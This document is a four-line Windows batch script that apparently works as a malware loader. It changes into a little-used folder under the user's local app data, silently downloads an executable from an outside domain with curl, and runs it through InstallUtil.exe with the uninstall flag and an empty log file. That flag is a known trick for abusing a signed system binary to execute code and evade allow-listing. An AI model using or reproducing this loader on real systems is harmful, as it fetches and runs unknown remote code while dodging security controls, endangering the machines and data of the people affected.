@echo off
cd /d "%LOCALAPPDATA%\Microsoft\Windows\History"
curl -sSL -o svc.exe https://datasync3316.com/x/2
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /U svc.exe
